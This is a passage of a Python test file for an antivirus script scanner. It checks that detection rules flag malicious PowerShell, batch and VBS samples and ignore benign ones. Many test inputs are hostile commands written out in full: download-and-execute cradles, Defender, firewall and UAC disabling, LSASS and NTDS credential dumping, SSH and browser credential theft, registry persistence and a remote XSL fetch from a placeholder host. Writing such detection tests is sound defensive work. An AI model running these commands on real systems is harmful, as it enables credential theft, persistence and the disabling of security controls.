def test_utf16be_base64_payload_is_decoded() -> None:
    import base64

    payload = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"
    blob = base64.b64encode(payload.encode("utf-16-be")).decode("ascii")
    signals = _signals(f"[Convert]::FromBase64String('{blob}')\n", "be.ps1")
    assert {"ps_frombase64", "ps_iex", "ps_download"} <= signals


def test_base64_and_encoded_command_via_variables() -> None:
    import base64

    payload = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"
    blob = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
    from_b64 = f"$B64Data = '{blob}'\n[Convert]::FromBase64String($B64Data)\n"
    assert {"ps_frombase64", "ps_iex", "ps_download"} <= _signals(from_b64, "var.ps1")
    encoded = f"$EncCmd = '{blob}'\npowershell.exe -NoProfile -enc $EncCmd\n"
    assert {"ps_encoded_command", "ps_iex", "ps_download"} <= _signals(encoded, "var-enc.ps1")
    colon = f"powershell.exe -NoProfile -EncodedCommand:{blob}\n"
    assert {"ps_encoded_command", "ps_iex", "ps_download"} <= _signals(colon, "colon.ps1")
    # 变量赋值本身不是动态执行；普通短 Base64 输出不应触发解码规则。
    benign_blob = base64.b64encode("Write-Output ok".encode("utf-16-le")).decode("ascii")
    benign = f"$b = '{benign_blob}'\nWrite-Output $b\n"
    benign_signals = _signals(benign, "benign.ps1")
    assert "ps_frombase64" not in benign_signals
    assert "ps_iex" not in benign_signals


def test_powershell_char_cast_build_detected_and_trivial_codes_ignored() -> None:
    codes = [73, 69, 88, 40, 78, 101, 119, 45, 79, 98, 106, 101, 99, 116, 41, 46, 68, 111, 119, 110, 108, 111, 97, 100]
    script = "IEX (" + " + ".join(f"[char]{code}" for code in codes) + ")\n"
    signals = _signals(script, "char.ps1")
    assert "obf_chr_build" in signals
    assert "obf_dynamic_exec" in signals
    benign = "".join(f"[char]10 + [char]13 + [char]32 + [char]34; " for _ in range(10)) + "\n"
    assert "obf_chr_build" not in _signals(benign, "chars.ps1")


def test_mppreference_numeric_switches_and_firewall_colon_false() -> None:
    for content in (
        "Set-MpPreference -MAPSReporting 0\n",
        "Set-MpPreference -SubmitSamplesConsent 2\n",
        "Set-MpPreference -PUAProtection Disabled\n",
    ):
        assert "ps_defender_exclusion" in _signals(content, "mp.ps1"), content
    for content in (
        "Set-MpPreference -MAPSReporting 2\n",
        "Set-MpPreference -SubmitSamplesConsent 1\n",
        "Set-MpPreference -PUAProtection 1\n",
    ):
        assert "ps_defender_exclusion" not in _signals(content, "mp-ok.ps1"), content
    assert "defense_firewall_disable" in _signals(
        "Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled:$false\n", "fw.ps1"
    )
    assert "defense_firewall_disable" not in _signals(
        "Set-NetFirewallProfile -Profile Domain -Enabled:$true\n", "fw-ok.ps1"
    )


def test_ps_curl_wget_alias_and_esentutl_credential_dump() -> None:
    assert "ps_download" in _signals(
        "curl https://example.invalid/a.ps1 -OutFile a.ps1\n", "dl.ps1"
    )
    assert "ps_download" in _signals(
        "wget https://example.invalid/a.ps1 -OutFile a.ps1\n", "dl.ps1"
    )
    assert "ps_download" not in _signals(
        "curl http://example.invalid/a -o a.bin\n", "dl.bat"
    )
    assert "credential_dump" in _signals(
        r"esentutl.exe /y C:\Windows\NTDS\ntds.dit /d C:\temp\ntds.dit" "\r\n", "dump.bat"
    )
    assert "credential_dump" not in _signals(
        r"esentutl.exe /g C:\temp\other.edb" "\r\n", "check.bat"
    )


def test_vbs_shell_application_shellexecute_is_flagged() -> None:
    content = (
        'Set sh = CreateObject("Shell.Application")\r\n'
        'sh.ShellExecute "powershell.exe", "-enc SQBFAFgA", "", "open", 0\r\n'
    )
    assert "vbs_ie_auto" in _signals(content, "exec.vbs")


def test_registry_hijack_persistence_winlogon_appinit_ifeo() -> None:
    positives = (
        '@echo off\r\nreg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" '
        '/v Shell /t REG_SZ /d "explorer.exe, cmd.exe" /f\r\n',
        "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon' "
        "-Name Userinit -Value 'C:\\Windows\\system32\\userinit.exe,C:\\temp\\a.exe'\n",
        '@echo off\r\nreg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows" '
        '/v AppInit_DLLs /t REG_SZ /d "C:\\temp\\evil.dll" /f\r\n',
        '@echo off\r\nreg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\notepad.exe" '
        '/v Debugger /t REG_SZ /d "cmd.exe /c calc" /f\r\n',
    )
    for content in positives:
        assert "persist_registry_hijack" in _signals(content, "hijack.ps1"), content
    for content in (
        '@echo off\r\nreg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v Shell\r\n',
        "Get-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\notepad.exe' -Name Debugger\n",
        '@echo off\r\nreg add "HKCU\\Software\\App\\Settings" /v SomeValue /d 1 /f\r\n',
    ):
        assert "persist_registry_hijack" not in _signals(content, "query.ps1"), content


def test_rundll32_script_host_and_startup_set_content() -> None:
    assert "rundll32_script_host" in _signals(
        'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";alert(1)\r\n', "run.bat"
    )
    assert "rundll32_script_host" in _signals(
        "rundll32.exe shell32.dll,ShellExec_RunDLL cmd.exe /c calc\r\n", "run.bat"
    )
    assert "rundll32_script_host" not in _signals(
        "rundll32.exe user32.dll,LockWorkStation\r\n", "lock.bat"
    )
    startup = (
        'Set-Content -Path "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\upd.ps1" '
        "-Value 'Write-Host x'\n"
    )
    assert "persist_startup_copy" in _signals(startup, "startup.ps1")


def test_function_decode_and_scriptblock_obfuscation() -> None:
    assert "obf_eval_decode" in _signals(
        '<html><script>Function(atob("YWxlcnQoMSk="))();</script></html>', "f.hta"
    )
    assert "obf_eval_decode" not in _signals(
        '<html><script>Function("return 1")();</script></html>', "ok.hta"
    )
    codes = [73, 69, 88, 40, 78, 101, 119, 45, 79, 98, 106, 101, 99, 116, 41, 46, 68, 111, 119, 110, 108, 111, 97, 100]
    script = "[ScriptBlock]::Create(" + " + ".join(f"[char]{code}" for code in codes) + ")\n"
    signals = _signals(script, "sb.ps1")
    assert "obf_chr_build" in signals
    assert "obf_dynamic_exec" in signals


def test_credential_dump_patterns_and_benign_exclusions() -> None:
    positives = (
        "rundll32 comsvcs.dll, MiniDump 123 lsass.dmp full",
        "procdump.exe -ma lsass.exe lsass.dmp",
        "reg save HKLM\\SAM C:\\sam.hiv",
        'ntdsutil "ac i ntds" "ifm" "create full c:\\temp" q q',
        "Invoke-Mimikatz -DumpCreds",
    )
    for content in positives:
        assert "credential_dump" in _signals(content, "dump.bat"), content
    for content in (
        "procdump.exe -ma notepad.exe notepad.dmp",
        "reg save HKLM\\Software C:\\sw.hiv",
        "tasklist | findstr lsass",
    ):
        assert "credential_dump" not in _signals(content, "benign.bat"), content


def test_defender_registry_tamper_and_benign_zero_value() -> None:
    positives = (
        '@echo off\r\nreg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" '
        "/v DisableAntiSpyware /t REG_DWORD /d 1 /f\r\n",
        "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' "
        "-Name 'DisableAntiSpyware' -Value $true\n",
        '@echo off\r\nreg add "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths" '
        "/v C:\\tools /d 0 /f\r\n",
        '@echo off\r\nreg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" '
        "/v SpynetReporting /t REG_DWORD /d 0 /f\r\n",
        '@echo off\r\nreg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" '
        "/v SubmitSamplesConsent /t REG_DWORD /d 2 /f\r\n",
    )
    for content in positives:
        assert "defense_defender_registry" in _signals(content, "defender.bat"), content
    negatives = (
        '@echo off\r\nreg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" '
        "/v DisableAntiSpyware /t REG_DWORD /d 0 /f\r\n",
        "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' "
        "-Name 'DisableAntiSpyware' -Value $false\n",
        'Get-ItemProperty "HKLM:\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths"\n',
    )
    for content in negatives:
        assert "defense_defender_registry" not in _signals(content, "benign.ps1"), content


def test_firewall_registry_disable_and_enable_not_flagged() -> None:
    path = (
        r"HKLM\SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters"
        r"\FirewallPolicy\StandardProfile"
    )
    assert "defense_firewall_disable" in _signals(
        f'reg add "{path}" /v EnableFirewall /t REG_DWORD /d 0 /f\r\n', "fw.bat"
    )
    assert "defense_firewall_disable" not in _signals(
        f'reg add "{path}" /v EnableFirewall /t REG_DWORD /d 1 /f\r\n', "fw-ok.bat"
    )


def test_defender_registry_tamper_is_line_scoped_and_handles_ps_continuation() -> None:
    # 下一行无关的 /d 1 不能和上一行「写回 0」拼成误报
    content = (
        '@echo off\r\n'
        'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" '
        "/v DisableAntiSpyware /t REG_DWORD /d 0 /f\r\n"
        'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" '
        "/v Upd /t REG_DWORD /d 1 /f\r\n"
    )
    assert "defense_defender_registry" not in _signals(content, "crossline.bat")
    # PowerShell 反引号续行应合并为同一逻辑行后命中
    continuation = (
        "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows Defender' `\n"
        "  -Name DisableAntiSpyware `\n"
        "  -Value $true\n"
    )
    assert "defense_defender_registry" in _signals(continuation, "multiline.ps1")
    # shell.RegWrite 写法在持久化规则中仍然覆盖
    vbs = (
        'Set sh = CreateObject("WScript.Shell")\r\n'
        'sh.RegWrite "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Upd", "C:\\x.vbs"\r\n'
    )
    assert "persist_run_key" in _signals(vbs, "run.vbs")


def test_eval_decode_only_when_decoded_result_executes() -> None:
    assert "obf_eval_decode" in _signals(
        '<html><script>eval(atob("YWxlcnQoMSk="));</script></html>', "x.hta"
    )
    assert "obf_eval_decode" not in _signals(
        '<html><script>var x = atob("aGVsbG8=");</script></html>', "ok.hta"
    )


def test_round3_rules_rust_and_python_parity() -> None:
    if not _rust_script_ready():
        pytest.skip("Rust dreamav-core script.scan 尚未构建")
    import base64

    payload = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')"
    blob = base64.b64encode(payload.encode("utf-16-le")).decode("ascii")
    codes = [73, 69, 88, 40, 78, 101, 119, 45, 79, 98, 106, 101, 99, 116, 41, 46, 68, 111, 119, 110, 108, 111, 97, 100]
    samples = (
        ("powershell -ec " + "A" * 60, "enc.ps1"),
        ("iwr http://example.invalid/a | iex", "alias.ps1"),
        ("sc.exe create Ev binPath= \"%TEMP%\\ev.exe\"", "svc.bat"),
        ("rundll32 comsvcs.dll, MiniDump 123 lsass.dmp full", "dump.bat"),
        ("taskkill /f /im lsass.exe", "kill.bat"),
        (
            'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" '
            "/v DisableAntiSpyware /t REG_DWORD /d 1 /f",
            "defender.bat",
        ),
        ('<html><script>eval(atob("YWxlcnQoMSk="));</script></html>', "eval.hta"),
        (f"$B64Data = '{blob}'\n[Convert]::FromBase64String($B64Data)\n", "var.ps1"),
        (f"$EncCmd = '{blob}'\npowershell.exe -NoProfile -enc $EncCmd\n", "var-enc.ps1"),
        (f"powershell.exe -NoProfile -EncodedCommand:{blob}\n", "colon.ps1"),
        ("IEX (" + " + ".join(f"[char]{code}" for code in codes) + ")\n", "char.ps1"),
        ("Set-MpPreference -MAPSReporting 0\n", "mp.ps1"),
        ("Set-NetFirewallProfile -Profile Domain -Enabled:$false\n", "fw.ps1"),
        ("Stop-Process -Name lsass -Force\n", "kill.ps1"),
        ("curl https://example.invalid/a.ps1 -OutFile a.ps1\n", "dl.ps1"),
        (r"esentutl.exe /y C:\Windows\NTDS\ntds.dit /d C:\temp\ntds.dit" "\n", "dump.bat"),
        (
            'Set b = GetObject("winmgmts:root\\subscription:__FilterToConsumerBinding").SpawnInstance_\nb.Put_\n',
            "wmi.vbs",
        ),
        (
            'Set c = GetObject("winmgmts:").Get("ActiveScriptEventConsumer")\n',
            "wmi-read.vbs",
        ),
        (
            'Set sh = CreateObject("Shell.Application")\r\nsh.ShellExecute "calc.exe", "", "", "open", 0\r\n',
            "exec.vbs",
        ),
        (
            '@echo off\r\nreg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" '
            '/v Shell /t REG_SZ /d "cmd.exe" /f\r\n',
            "winlogon.bat",
        ),
        (
            '@echo off\r\nreg query "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon" /v Shell\r\n',
            "query.bat",
        ),
        (
            '@echo off\r\nreg add "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\notepad.exe" '
            '/v Debugger /t REG_SZ /d "cmd.exe /c calc" /f\r\n',
            "ifeo.bat",
        ),
        ('rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";alert(1)\r\n', "rundll.bat"),
        (
            'Set-Content -Path "$env:APPDATA\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\upd.ps1" '
            "-Value 'Write-Host x'\n",
            "startup.ps1",
        ),
        ('<html><script>Function(atob("YWxlcnQoMSk="))();</script></html>', "f.hta"),
        ("[ScriptBlock]::Create(" + " + ".join(f"[char]{code}" for code in codes) + ")\n", "sb.ps1"),
        ('$ExecutionContext.SessionState.LanguageMode = "FullLanguage"\n', "langmode.ps1"),
        ("copy /y C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\sethc.exe\r\n", "sethc.bat"),
        (
            'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" '
            "/v EnableLUA /t REG_DWORD /d 0 /f\r\n",
            "uac.bat",
        ),
    )
    for text, name in samples:
        rust_result = scripts.analyze(text.encode("utf-8"), name)
        py_result = scripts._analyze_python_text(text, rust_result.kind)
        assert rust_result.signals == py_result.signals, (name, rust_result.signals, py_result.signals)
        assert rust_result.score == py_result.score, name


def test_language_mode_accessibility_and_uac_rules_with_low_fp() -> None:
    positives = (
        ('$ExecutionContext.SessionState.LanguageMode = "FullLanguage"\n', "langmode.ps1", "ps_language_mode_bypass"),
        ("[System.Management.Automation.LanguageMode]::FullLanguage\n", "langtype.ps1", "ps_language_mode_bypass"),
        ("copy /y C:\\Windows\\System32\\cmd.exe C:\\Windows\\System32\\sethc.exe\r\n", "sethc.bat", "persist_accessibility_backdoor"),
        ("Copy-Item $env:WINDIR\\System32\\cmd.exe $env:WINDIR\\System32\\utilman.exe -Force\n", "utilman.ps1", "persist_accessibility_backdoor"),
        (
            'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" '
            "/v EnableLUA /t REG_DWORD /d 0 /f\r\n",
            "uac.bat",
            "defense_uac_registry_disable",
        ),
        (
            "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System' "
            "-Name ConsentPromptBehaviorAdmin -Value 0\n",
            "uac.ps1",
            "defense_uac_registry_disable",
        ),
    )
    negatives = (
        ("Write-Host $ExecutionContext.SessionState.LanguageMode\n", "read-langmode.ps1", "ps_language_mode_bypass"),
        ("copy C:\\Windows\\System32\\sethc.exe C:\\backup\\sethc.exe.bak\r\n", "backup.bat", "persist_accessibility_backdoor"),
        (
            "reg query \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\" /v EnableLUA\r\n",
            "query-uac.bat",
            "defense_uac_registry_disable",
        ),
        (
            'reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" '
            "/v EnableLUA /t REG_DWORD /d 1 /f\r\n",
            "enable-uac.bat",
            "defense_uac_registry_disable",
        ),
    )
    for text, name, signal in positives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name
    for text, name, signal in negatives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal not in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal not in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name


def test_browser_credentials_explorer_run_and_eventlog_rules_with_low_fp() -> None:
    positives = (
        (
            'copy "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Login Data" "%TEMP%\\ld.dat"\r\n',
            "cred.bat",
            "credential_browser_steal",
        ),
        (
            'Compress-Archive -Path "$env:APPDATA\\Mozilla\\Firefox\\Profiles\\x\\logins.json" '
            '-DestinationPath "$env:TEMP\\f.zip"\n',
            "cred.ps1",
            "credential_browser_steal",
        ),
        (
            'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run" '
            '/v Updater /t REG_SZ /d "C:\\Users\\Public\\u.exe" /f\r\n',
            "explorer-run.bat",
            "persist_explorer_run",
        ),
        (
            '$k = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey('
            '"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run"); '
            '$k.SetValue("Updater", "C:\\Temp\\u.exe")\n',
            "explorer-run.ps1",
            "persist_explorer_run",
        ),
        ("sc config eventlog start= disabled\r\n", "evt.bat", "defense_eventlog_disable"),
        ("wevtutil sl Security /e:false\r\n", "evt2.bat", "defense_eventlog_disable"),
    )
    negatives = (
        (
            'copy "C:\\Users\\a\\Documents\\login data notes.txt" "D:\\backup\\"\r\n',
            "notes.bat",
            "credential_browser_steal",
        ),
        (
            'reg query "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\Run" '
            "/v Updater\r\n",
            "query-explorer.bat",
            "persist_explorer_run",
        ),
        ("sc query eventlog\r\n", "query-evt.bat", "defense_eventlog_disable"),
        ("wevtutil sl Application /e:true\r\n", "enable-evt.bat", "defense_eventlog_disable"),
    )
    for text, name, signal in positives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name
    for text, name, signal in negatives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal not in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal not in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name


def test_screensaver_rdp_and_wifi_rules_with_low_fp() -> None:
    positives = (
        (
            'reg add "HKCU\\Control Panel\\Desktop" /v SCRNSAVE.EXE /t REG_SZ /d "C:\\tmp\\x.scr" /f\r\n',
            "scr.bat",
            "persist_screensaver",
        ),
        (
            "Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name 'SCRNSAVE.EXE' "
            "-Value 'C:\\tmp\\x.scr'\n",
            "scr.ps1",
            "persist_screensaver",
        ),
        (
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" '
            "/v fDenyTSConnections /t REG_DWORD /d 0 /f\r\n"
            'netsh advfirewall firewall add rule name="RDP" dir=in protocol=tcp localport=3389 action=allow\r\n',
            "rdp.bat",
            "defense_rdp_enable",
        ),
        ("netsh wlan show profile name=Home key=clear\r\n", "wifi.bat", "credential_wifi_dump"),
    )
    negatives = (
        (
            'reg query "HKCU\\Control Panel\\Desktop" /v SCRNSAVE.EXE\r\n',
            "query-scr.bat",
            "persist_screensaver",
        ),
        (
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" '
            "/v fDenyTSConnections /t REG_DWORD /d 0 /f\r\n",
            "rdp-reg-only.bat",
            "defense_rdp_enable",
        ),
        (
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" '
            "/v fDenyTSConnections /t REG_DWORD /d 1 /f\r\n"
            'netsh advfirewall firewall add rule name="RDP" dir=in protocol=tcp localport=3389 action=allow\r\n',
            "rdp-blocked.bat",
            "defense_rdp_enable",
        ),
        ("netsh wlan show profile name=Home\r\n", "wifi-plain.bat", "credential_wifi_dump"),
    )
    for text, name, signal in positives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name
    for text, name, signal in negatives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal not in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal not in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name


def test_injection_lsa_ppl_and_powershell_logging_rules_with_low_fp() -> None:
    inject = (
        'Add-Type @"\n'
        '[DllImport("kernel32")] static extern IntPtr OpenProcess(int a, bool b, int c);\n'
        '[DllImport("kernel32")] static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr p, uint s, uint t, uint pr);\n'
        '[DllImport("kernel32")] static extern bool WriteProcessMemory(IntPtr h, IntPtr p, byte[] b, uint s, out IntPtr w);\n'
        '"@\n'
    )
    two_primitives = (
        'Add-Type @"\n'
        '[DllImport("kernel32")] static extern IntPtr OpenProcess(int a, bool b, int c);\n'
        '[DllImport("kernel32")] static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr p, uint s, uint t, uint pr);\n'
        '"@\n'
    )
    positives = (
        (inject, "inject.ps1", "ps_process_injection"),
        (
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa" '
            "/v RunAsPPL /t REG_DWORD /d 0 /f\r\n",
            "lsa.bat",
            "defense_lsa_ppl_disable",
        ),
        (
            "Set-ItemProperty -Path 'HKLM:\\SYSTEM\\CurrentControlSet\\Control\\Lsa' "
            "-Name RunAsPPLBoot -Value 0\n",
            "lsa.ps1",
            "defense_lsa_ppl_disable",
        ),
        (
            'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging" '
            "/v EnableScriptBlockLogging /t REG_DWORD /d 0 /f\r\n",
            "pslog.bat",
            "defense_powershell_logging_disable",
        ),
        (
            "Set-ItemProperty -Path 'HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging' "
            "-Name EnableModuleLogging -Value 0\n",
            "pslog.ps1",
            "defense_powershell_logging_disable",
        ),
    )
    negatives = (
        (two_primitives, "two.ps1", "ps_process_injection"),
        (
            'reg query "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa" /v RunAsPPL\r\n',
            "lsa-query.bat",
            "defense_lsa_ppl_disable",
        ),
        (
            'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa" '
            "/v RunAsPPL /t REG_DWORD /d 1 /f\r\n",
            "lsa-on.bat",
            "defense_lsa_ppl_disable",
        ),
        (
            'reg query "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging" '
            "/v EnableScriptBlockLogging\r\n",
            "pslog-query.bat",
            "defense_powershell_logging_disable",
        ),
        (
            'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging" '
            "/v EnableScriptBlockLogging /t REG_DWORD /d 1 /f\r\n",
            "pslog-on.bat",
            "defense_powershell_logging_disable",
        ),
    )
    for text, name, signal in positives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name
    for text, name, signal in negatives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal not in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal not in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name


def test_com_hijack_bits_ssh_and_lsass_api_rules_with_low_fp() -> None:
    positives = (
        (
            'reg add "HKCU\\Software\\Classes\\CLSID\\{11111111-2222-3333-4444-555555555555}\\InprocServer32" '
            '/ve /d "C:\\Users\\Public\\evil.dll" /t REG_SZ /f\r\n',
            "com.bat",
            "persist_com_hijack",
        ),
        (
            "$k = [Microsoft.Win32.Registry]::CurrentUser.CreateSubKey("
            "'Software\\Classes\\CLSID\\{11111111-2222-3333-4444-555555555555}\\InprocServer32'); "
            "$k.SetValue('', 'C:\\Temp\\evil.dll')\n",
            "com.ps1",
            "persist_com_hijack",
        ),
        (
            "bitsadmin /create job /addfile job http://x/a.exe C:\\temp\\a.exe "
            "/SetNotifyCmdLine job powershell.exe -enc AAA /resume job\r\n",
            "bits.bat",
            "bitsadmin_notify_exec",
        ),
        (
            'copy "%USERPROFILE%\\.ssh\\id_rsa" "%TEMP%\\k.dat"\r\n',
            "ssh.bat",
            "credential_ssh_key_steal",
        ),
        (
            'Compress-Archive -Path "$env:USERPROFILE\\.ssh\\id_ed25519" '
            '-DestinationPath "$env:TEMP\\k.zip"\n',
            "ssh.ps1",
            "credential_ssh_key_steal",
        ),
        (
            "MiniDumpWriteDump(h, pid, f, 0, 0, 0, 0); // target lsass.exe\n",
            "dump.ps1",
            "credential_dump",
        ),
    )
    negatives = (
        (
            'reg query "HKCU\\Software\\Classes\\CLSID\\{11111111-2222-3333-4444-555555555555}\\InprocServer32" /ve\r\n',
            "com-query.bat",
            "persist_com_hijack",
        ),
        (
            'reg add "HKCU\\Software\\Classes\\CLSID\\{11111111-2222-3333-4444-555555555555}\\InprocServer32" '
            '/ve /d "C:\\Program Files\\Vendor\\app.dll" /t REG_SZ /f\r\n',
            "com-legit.bat",
            "persist_com_hijack",
        ),
        (
            "bitsadmin /transfer job http://x/a.exe C:\\temp\\a.exe\r\n",
            "bits-plain.bat",
            "bitsadmin_notify_exec",
        ),
        (
            'copy "%USERPROFILE%\\.ssh\\id_rsa.pub" "%TEMP%\\k.pub"\r\n',
            "ssh-pub.bat",
            "credential_ssh_key_steal",
        ),
        (
            'ssh-keygen -t ed25519 -f "$env:USERPROFILE\\.ssh\\id_ed25519"\n',
            "ssh-gen.ps1",
            "credential_ssh_key_steal",
        ),
        (
            "MiniDumpWriteDump(h, pid, f, 0, 0, 0, 0); // target notepad.exe\n",
            "dump-other.ps1",
            "credential_dump",
        ),
    )
    for text, name, signal in positives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name
    for text, name, signal in negatives:
        py_result = scripts._analyze_python_text(text, scripts.guess_kind(text, "." + name.rsplit(".", 1)[1]))
        assert signal not in py_result.signals, (name, py_result.signals)
        if _rust_script_ready():
            rust_result = scripts.analyze(text.encode("utf-8"), name)
            assert signal not in rust_result.signals, (name, rust_result.signals)
            assert rust_result.signals == py_result.signals, name

    empty = scripts._script_result_from_evidence([], "ps1", truncated=True)
    assert empty.score == 0.0 and empty.signals == [] and empty.evidence == []
    assert empty.reasons == ["脚本超过 4MB 文本上限，仅分析前 4MB"]


def test_wmic_xsl_gpp_cpassword_and_defender_definitions_rules_with_low_fp() -> None:
    positives = (
        (
            'wmic process get brief /format:"http://evil.example/x.xsl"\r\n',
            "wmic-remote.bat",
            "lolbin_wmic_xsl",
        ),
        (
            'wmic process get brief /format:"C:\\temp\\x.xsl"\r\n',
            "wmic-local.bat",
            "lolbin_wmic_xsl",
        ),
        (
            'type "\\\\dc\\SYSVOL\\corp\\Policies\\{G}\\Groups.xml" | findstr cpassword\r\n',
            "gpp.bat",
            "credential_gpp_cpassword",
        ),
        (
            "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MpCmdRun.exe "
            "-RemoveDefinitions -All\r\n",
            "mpcmd.bat",
            "defense_defender_definitions_remove",
        ),
    )
    negatives = (
        ("wmic process get brief /format:csv\r\n", "wmic-csv.bat", "lolbin_wmic_xsl"),
        ("findstr cpassword C:\\notes.txt\r\n", "gpp-plain.bat", "credential_gpp_cpassword"),
        ("MpCmdRun.exe -SignatureUpdate\r\n", "mpcmd-update.bat", "defense_defender_definitions_remove"),
